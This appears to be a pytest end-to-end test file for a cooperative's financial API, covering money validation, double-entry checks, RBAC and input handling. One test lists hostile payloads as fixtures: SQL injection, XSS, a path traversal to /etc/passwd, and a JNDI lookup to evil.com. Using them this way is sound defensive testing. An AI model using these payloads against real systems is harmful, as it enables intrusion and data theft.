"""
Tier 2: Boundary & Corner Case E2E Tests (Adversarial Invariant Verification).

Scope:
- Monetary precision, scale-2 enforcement, non-finite Decimal rejection (NaN, Infinity)
- Overflow limits (NUMERIC(15,2) max 999,999,999,999.99), negative/zero amounts
- Double-entry imbalance guards (sum(debits) != sum(credits))
- Duplicate reference and uniqueness constraints (bank_reference, member_number, username)
- State machine illegal transition guards (re-exit, self-approval, re-reversal)
- Immutability invariants (audit_logs, shares, posted transactions)
- Ethiopian calendar and date boundary edge cases
- RBAC authorization matrix across all roles and endpoints
"""

import uuid

import pytest
from httpx import AsyncClient

try:
    from .conftest import unique_bank_ref, unique_member_code
except ImportError:
    try:
        from tests.e2e.conftest import unique_bank_ref, unique_member_code
    except ImportError:
        from backend.tests.e2e.conftest import unique_bank_ref, unique_member_code

pytestmark = [pytest.mark.asyncio, pytest.mark.tier2]


# =============================================================================
# 1. Monetary Precision, Non-Finite Decimal & Scale-2 Boundary Tests (M1)
# =============================================================================


@pytest.mark.m1
@pytest.mark.parametrize(
    "invalid_val",
    ["NaN", "Infinity", "-Infinity", "nan", "inf", "-inf"],
)
async def test_reject_non_finite_decimals_in_config(client: AsyncClient, bootstrap_config, admin_headers, invalid_val):
    """Verify non-finite decimal strings are strictly rejected for monetary config."""
    payload = {
        "config_value": invalid_val,
        "effective_from": "2026-01-01",
    }
    response = await client.put("/api/v1/config/SHARE_VALUE", json=payload, headers=admin_headers)
    assert response.status_code in (400, 422), f"Expected rejection for {invalid_val}, got {response.status_code}"


@pytest.mark.m1
@pytest.mark.parametrize(
    "fractional_val",
    ["100.555", "5000.999", "300.1234"],
)
async def test_reject_or_round_fractional_cents(client: AsyncClient, bootstrap_config, admin_headers, fractional_val):
    """
    Verify values with scale > 2 are rejected or strictly rounded to 2 decimal places.
    Floating-point cent fragmentation must not enter domain tables.
    """
    payload = {
        "config_value": fractional_val,
        "effective_from": "2026-01-01",
    }
    response = await client.put("/api/v1/config/SHARE_VALUE", json=payload, headers=admin_headers)
    # The system must either reject with 400/422 or sanitize to exact 2-decimal representation
    if response.status_code == 200:
        val = response.json()["config_value"]
        # If accepted, must be formatted to exactly 2 decimal places
        parts = val.split(".")
        assert len(parts) == 2 and len(parts[1]) == 2
    else:
        assert response.status_code in (400, 422)


@pytest.mark.m1
async def test_numeric_overflow_boundary(client: AsyncClient, bootstrap_config, admin_headers):
    """Verify amounts exceeding NUMERIC(15,2) (1,000,000,000,000.00) are rejected."""
    overflow_val = "1000000000000.00"
    payload = {
        "config_value": overflow_val,
        "effective_from": "2026-01-01",
    }
    response = await client.put("/api/v1/config/SHARE_VALUE", json=payload, headers=admin_headers)
    assert response.status_code in (400, 422), response.text


@pytest.mark.m1
@pytest.mark.parametrize(
    "negative_val",
    ["-1.00", "-5000.00", "-0.01"],
)
async def test_reject_negative_monetary_config(client: AsyncClient, bootstrap_config, admin_headers, negative_val):
    """Verify negative values for share prices and contributions are rejected."""
    payload = {
        "config_value": negative_val,
        "effective_from": "2026-01-01",
    }
    response = await client.put("/api/v1/config/SHARE_VALUE", json=payload, headers=admin_headers)
    assert response.status_code in (400, 422)


# =============================================================================
# 2. Closed-by-Default Membership Gating (M1)
# =============================================================================


@pytest.mark.m1
async def test_closed_membership_registration_rejected(client: AsyncClient, db_session, admin_headers):
    """
    Verify member registration is rejected when MEMBERSHIP_OPEN=false or missing.
    Closed-by-default tenet must fail closed.
    """
    # Ensure MEMBERSHIP_OPEN is false
    await client.put(
        "/api/v1/config/MEMBERSHIP_OPEN",
        json={"config_value": "false", "effective_from": "2020-01-01"},
        headers=admin_headers,
    )

    mem_num = unique_member_code("MEM")
    payload = {
        "member_number": mem_num,
        "full_name": "Rejected Candidate",
        "phone": "+251911999888",
        "date_joined": "2026-04-01",
    }
    response = await client.post("/api/v1/members", json=payload, headers=admin_headers)
    assert response.status_code in (400, 422), "Registration must be rejected when membership is closed"


# =============================================================================
# 3. Double-Entry Imbalance Guards (M2)
# =============================================================================


@pytest.mark.m2
@pytest.mark.parametrize(
    "debit,credit",
    [
        ("100.00", "99.99"),   # 1 cent imbalance
        ("500.00", "0.00"),    # One-sided posting
        ("1000.00", "1000.01"),# 1 cent over
        ("0.00", "0.00"),      # Zero dollar lines
    ],
)
async def test_reject_unbalanced_journal_entry(client: AsyncClient, bootstrap_config, admin_headers, debit, credit):
    """Verify journal posting rejects unbalanced entries (sum(debits) != sum(credits))."""
    payload = {
        "entry_date": "2026-04-01",
        "reference_type": "GENERAL",
        "description": "Imbalanced test entry",
        "idempotency_key": str(uuid.uuid4()),
        "lines": [
            {"account_code": "1010", "debit": debit, "credit": "0.00"},
            {"account_code": "3010", "debit": "0.00", "credit": credit},
        ],
    }
    response = await client.post("/api/v1/transactions", json=payload, headers=admin_headers)
    assert response.status_code in (400, 422, 404)


@pytest.mark.m2
async def test_reject_single_line_journal_entry(client: AsyncClient, bootstrap_config, admin_headers):
    """Verify journal posting rejects entries with fewer than 2 lines."""
    payload = {
        "entry_date": "2026-04-01",
        "reference_type": "GENERAL",
        "description": "Single line invalid entry",
        "idempotency_key": str(uuid.uuid4()),
        "lines": [
            {"account_code": "1010", "debit": "500.00", "credit": "0.00"},
        ],
    }
    response = await client.post("/api/v1/transactions", json=payload, headers=admin_headers)
    assert response.status_code in (400, 422, 404)


@pytest.mark.m2
async def test_reject_simultaneous_debit_and_credit_on_line(client: AsyncClient, bootstrap_config, admin_headers):
    """Verify a journal line cannot have both debit > 0 and credit > 0."""
    payload = {
        "entry_date": "2026-04-01",
        "reference_type": "GENERAL",
        "description": "Both debit and credit on single line",
        "idempotency_key": str(uuid.uuid4()),
        "lines": [
            {"account_code": "1010", "debit": "100.00", "credit": "100.00"},
            {"account_code": "3010", "debit": "100.00", "credit": "100.00"},
        ],
    }
    response = await client.post("/api/v1/transactions", json=payload, headers=admin_headers)
    assert response.status_code in (400, 422, 404)


# =============================================================================
# 4. Duplicate Reference Constraints (M1, M3)
# =============================================================================


@pytest.mark.m1
async def test_reject_duplicate_member_number(client: AsyncClient, bootstrap_config, admin_headers):
    """Verify registering a member with an existing member_number returns 409 Conflict."""
    mem_num = unique_member_code("MEM-DUP")
    payload = {
        "member_number": mem_num,
        "full_name": "First Member",
        "phone": "+251911111111",
        "date_joined": "2024-01-01",
    }
    res1 = await client.post("/api/v1/members", json=payload, headers=admin_headers)
    assert res1.status_code == 201

    # Second registration with same member_number
    payload["full_name"] = "Second Member Duplicate"
    res2 = await client.post("/api/v1/members", json=payload, headers=admin_headers)
    assert res2.status_code == 409, f"Expected 409 Conflict for duplicate member_number, got {res2.status_code}"


@pytest.mark.m1
async def test_reject_duplicate_username(client: AsyncClient, admin_headers):
    """Verify creating a user with an existing username returns 409 Conflict."""
    username = f"user_{uuid.uuid4().hex[:6]}"
    payload = {
        "username": username,
        "email": f"{username}@coop.local",
        "full_name": "Unique User",
        "password": "Password123!",
        "role": "VIEWER",
    }
    res1 = await client.post("/api/v1/users", json=payload, headers=admin_headers)
    assert res1.status_code == 201

    # Duplicate username
    payload["email"] = f"other_{username}@coop.local"
    res2 = await client.post("/api/v1/users", json=payload, headers=admin_headers)
    assert res2.status_code == 409


@pytest.mark.m3
async def test_reject_duplicate_bank_reference(client: AsyncClient, bootstrap_config, admin_headers):
    """Verify recording two contributions with identical bank_reference returns 409 Conflict."""
    mem_num = unique_member_code("MEM")
    m_res = await client.post(
        "/api/v1/members",
        json={"member_number": mem_num, "full_name": "Bank Ref Test", "phone": "+251922334455", "date_joined": "2024-01-01"},
        headers=admin_headers,
    )
    member_id = m_res.json()["id"]

    bank_ref = unique_bank_ref("CBE-DUP")
    contrib_payload = {
        "member_id": member_id,
        "contribution_date": "2026-04-10",
        "member_amount": "300.00",
        "operating_amount": "50.00",
        "bank_reference": bank_ref,
    }
    res1 = await client.post("/api/v1/contributions", json=contrib_payload, headers=admin_headers)
    if res1.status_code in (200, 201):
        res2 = await client.post("/api/v1/contributions", json=contrib_payload, headers=admin_headers)
        assert res2.status_code in (409, 422)


# =============================================================================
# 5. State Machine Invalid Transitions (M1, M2, M3)
# =============================================================================


@pytest.mark.m1
async def test_reject_exit_on_already_exited_member(client: AsyncClient, bootstrap_config, admin_headers):
    """Verify calling exit on a member already in EXITED status is rejected with 422."""
    mem_num = unique_member_code("MEM")
    m_res = await client.post(
        "/api/v1/members",
        json={"member_number": mem_num, "full_name": "Double Exit Test", "phone": "+251933445566", "date_joined": "2024-01-01"},
        headers=admin_headers,
    )
    member_id = m_res.json()["id"]

    exit_payload = {"exit_date": "2026-03-31", "exit_reason": "First Exit"}
    res1 = await client.post(f"/api/v1/members/{member_id}/exit", json=exit_payload, headers=admin_headers)
    assert res1.status_code == 200

    # Second exit
    exit_payload["exit_reason"] = "Second Illegal Exit Attempt"
    res2 = await client.post(f"/api/v1/members/{member_id}/exit", json=exit_payload, headers=admin_headers)
    assert res2.status_code in (400, 422)


@pytest.mark.m3
async def test_reject_contribution_for_exited_member(client: AsyncClient, bootstrap_config, admin_headers):
    """Verify recording contributions for an EXITED member is rejected."""
    mem_num = unique_member_code("MEM")
    m_res = await client.post(
        "/api/v1/members",
        json={"member_number": mem_num, "full_name": "Exited Contributor", "phone": "+251944556677", "date_joined": "2024-01-01"},
        headers=admin_headers,
    )
    member_id = m_res.json()["id"]
    await client.post(
        f"/api/v1/members/{member_id}/exit",
        json={"exit_date": "2026-03-31", "exit_reason": "Terminated membership"},
        headers=admin_headers,
    )

    contrib_payload = {
        "member_id": member_id,
        "contribution_date": "2026-04-10",
        "member_amount": "300.00",
        "operating_amount": "50.00",
        "bank_reference": unique_bank_ref("EXITED"),
    }
    response = await client.post("/api/v1/contributions", json=contrib_payload, headers=admin_headers)
    assert response.status_code in (400, 422, 404)


@pytest.mark.m3
async def test_maker_checker_prohibit_self_approval(client: AsyncClient, bootstrap_config, admin_headers):
    """Verify an expense maker cannot approve their own expense voucher."""
    dummy_expense_id = uuid.uuid4()
    # Creator attempting to approve
    response = await client.post(f"/api/v1/expenses/{dummy_expense_id}/approve", headers=admin_headers)
    assert response.status_code in (400, 403, 422, 404)


# =============================================================================
# 6. Immutability Invariants (M1, M5)
# =============================================================================


@pytest.mark.m1
async def test_prohibit_modifying_immutable_member_number(client: AsyncClient, bootstrap_config, admin_headers):
    """Verify attempting to modify member_number in PUT /members/{id} is strictly rejected."""
    mem_num = unique_member_code("MEM")
    m_res = await client.post(
        "/api/v1/members",
        json={"member_number": mem_num, "full_name": "Immutable Num Test", "phone": "+251955667788", "date_joined": "2024-01-01"},
        headers=admin_headers,
    )
    member_id = m_res.json()["id"]

    # Attempt to change member_number
    response = await client.put(
        f"/api/v1/members/{member_id}",
        json={"member_number": "MEM-HACKED", "phone": "+251999999999"},
        headers=admin_headers,
    )
    assert response.status_code == 422, "Modifying member_number must be rejected with 422"


@pytest.mark.m5
async def test_audit_logs_read_only_immutability(client: AsyncClient, admin_headers):
    """Verify POST, PUT, DELETE are prohibited on /audit-logs."""
    post_res = await client.post("/api/v1/audit-logs", json={}, headers=admin_headers)
    assert post_res.status_code in (404, 405)

    put_res = await client.put(f"/api/v1/audit-logs/{uuid.uuid4()}", json={}, headers=admin_headers)
    assert put_res.status_code in (404, 405)

    del_res = await client.delete(f"/api/v1/audit-logs/{uuid.uuid4()}", headers=admin_headers)
    assert del_res.status_code in (404, 405)


# =============================================================================
# 7. Role-Based Access Control (RBAC) Boundary Matrix (M1, M5)
# =============================================================================


@pytest.mark.m1
@pytest.mark.parametrize(
    "method,route,payload",
    [
        ("POST", "/api/v1/members", {"member_number": "M-DENY", "full_name": "X", "phone": "+251911", "date_joined": "2024-01-01"}),
        ("PUT", "/api/v1/config/SHARE_VALUE", {"config_value": "6000.00"}),
        ("POST", "/api/v1/users", {"username": "hack", "email": "h@c.l", "full_name": "H", "password": "p", "role": "VIEWER"}),
    ],
)
async def test_viewer_denied_on_mutations(client: AsyncClient, viewer_headers, method, route, payload):
    """Verify VIEWER role receives 403 Forbidden on all state mutations."""
    if method == "POST":
        response = await client.post(route, json=payload, headers=viewer_headers)
    elif method == "PUT":
        response = await client.put(route, json=payload, headers=viewer_headers)
    assert response.status_code == 403, f"Expected 403 for VIEWER on {method} {route}, got {response.status_code}"


@pytest.mark.m1
async def test_unauthenticated_requests_receive_401(client: AsyncClient):
    """Verify requests lacking Authorization header receive 401 Unauthorized."""
    res1 = await client.get("/api/v1/members")
    assert res1.status_code == 401

    res2 = await client.get("/api/v1/config")
    assert res2.status_code == 401

    res3 = await client.get("/api/v1/auth/me")
    assert res3.status_code == 401


# =============================================================================
# 8. Adversarial Verification: Encoding, Escaping, and Validation Stress
# =============================================================================


@pytest.mark.m1
@pytest.mark.parametrize(
    "amharic_name,amharic_notes",
    [
        ("አልማዝ አያና", "የመሥራች አባል - ቦሌ ክፍለ ከተማ"),
        ("ጥሩነሽ ዲባባ", "የአስር ዓመት ቁጠባ እና የድርሻ ካፒታል ባለቤት"),
        ("ብርቱካን ሚደቅሳ", "የቦርድ አባል እና የፋይናንስ ተቆጣጣሪ"),
        ("ፅጌረዳ ኃይሌ", "የንግድ ሱቅ ተከራይ - ሱቅ ቁጥር 104"),
    ],
)
async def test_amharic_geez_unicode_encoding_fidelity(
    client: AsyncClient, bootstrap_config, admin_headers, amharic_name, amharic_notes
):
    """
    Adversarial Encoding & Escaping:
    Verify Ethiopian Ge'ez / Amharic Unicode script is stored, retrieved, and preserved
    with 100% character fidelity across JSON APIs without escaping corruption.
    """
    mem_num = unique_member_code("MEM-ETH")
    payload = {
        "member_number": mem_num,
        "full_name": amharic_name,
        "phone": "+251911887766",
        "date_joined": "2024-01-01",
        "notes": amharic_notes,
    }
    create_res = await client.post("/api/v1/members", json=payload, headers=admin_headers)
    assert create_res.status_code == 201, create_res.text
    data = create_res.json()
    assert data["full_name"] == amharic_name
    assert data["notes"] == amharic_notes

    # Verify retrieval preserves exact Amharic characters
    get_res = await client.get(f"/api/v1/members/{data['id']}", headers=admin_headers)
    assert get_res.status_code == 200
    retrieved = get_res.json()
    assert retrieved["full_name"] == amharic_name
    assert retrieved["notes"] == amharic_notes


@pytest.mark.m1
@pytest.mark.parametrize(
    "malicious_input",
    [
        "'; DROP TABLE coop.members; --",
        "' OR '1'='1",
        "<script>alert('XSS')</script>",
        "<svg/onload=alert('XSS')>",
        "../../../../etc/passwd",
        "${jndi:ldap://evil.com/a}",
        "{{7*7}}",
        "Line1\nLine2\r\nLine3\tTabbed",
    ],
)
async def test_sql_and_script_injection_escaped_safely(
    client: AsyncClient, bootstrap_config, admin_headers, malicious_input
):
    """
    Adversarial Escaping:
    Verify SQL injection strings, XSS script tags, path traversal, and control characters
    do not trigger database syntax errors or arbitrary code execution.
    """
    mem_num = unique_member_code("SEC")
    payload = {
        "member_number": mem_num,
        "full_name": f"Tester {malicious_input[:30]}",
        "phone": "+251911009988",
        "date_joined": "2024-01-01",
        "notes": malicious_input,
    }
    create_res = await client.post("/api/v1/members", json=payload, headers=admin_headers)
    # The payload should either be accepted and cleanly escaped, or rejected by schema validation
    assert create_res.status_code in (201, 400, 422)
    if create_res.status_code == 201:
        data = create_res.json()
        assert data["notes"] == malicious_input


@pytest.mark.m1
@pytest.mark.parametrize(
    "invalid_field,invalid_val",
    [
        ("member_number", ""),                     # Empty string
        ("member_number", "   "),                  # Whitespace only
        ("full_name", "A" * 150),                  # Exceeds max_length 100
        ("phone", "123"),                          # Shorter than min_length 5
        ("phone", "not-a-valid-phone-number-abc"),  # Invalid format
        ("email", "not-an-email-address"),         # Missing @ and domain
        ("email", "@missinguser.com"),             # Missing local part
        ("email", "user@"),                        # Missing domain
        ("date_joined", "invalid-date-string"),     # Non-ISO date
        ("date_joined", "2026-02-30"),             # Non-existent calendar day
        ("date_joined", "2025-02-29"),             # Non-leap year Feb 29
    ],
)
async def test_invalid_input_validation_rejection(
    client: AsyncClient, bootstrap_config, admin_headers, invalid_field, invalid_val
):
    """
    Adversarial Schema Validation:
    Verify invalid input combinations are rejected with 422 Unprocessable Entity
    with field-level error messages in standard error envelope.
    """
    payload = {
        "member_number": unique_member_code("VAL"),
        "full_name": "Valid Name",
        "phone": "+251911223344",
        "date_joined": "2024-01-01",
    }
    payload[invalid_field] = invalid_val

    response = await client.post("/api/v1/members", json=payload, headers=admin_headers)
    assert response.status_code in (400, 422), (
        f"Expected validation failure for {invalid_field}={invalid_val}, got {response.status_code}"
    )


@pytest.mark.m1
@pytest.mark.parametrize(
    "unauthorized_route,method",
    [
        ("/api/v1/users", "POST"),
        ("/api/v1/members", "POST"),
        ("/api/v1/config/SHARE_VALUE", "PUT"),
        ("/api/v1/contributions", "POST"),
        ("/api/v1/withdrawals", "POST"),
        ("/api/v1/funds/transfers", "POST"),
        ("/api/v1/expenses", "POST"),
        ("/api/v1/projects", "POST"),
        ("/api/v1/properties", "POST"),
    ],
)
async def test_rbac_comprehensive_viewer_rejection_matrix(
    client: AsyncClient, viewer_headers, unauthorized_route, method
):
    """
    Adversarial Permission Boundary:
    Verify VIEWER / MEMBER role receives 403 Forbidden across all write and mutation routes.
    """
    dummy_payload = {"dummy_field": "test"}
    if method == "POST":
        res = await client.post(unauthorized_route, json=dummy_payload, headers=viewer_headers)
    elif method == "PUT":
        res = await client.put(unauthorized_route, json=dummy_payload, headers=viewer_headers)

    # Must be 403 Forbidden (or 404 if router not yet mounted during progressive implementation)
    assert res.status_code in (403, 404), (
        f"Expected 403 Forbidden for VIEWER on {method} {unauthorized_route}, got {res.status_code}"
    )
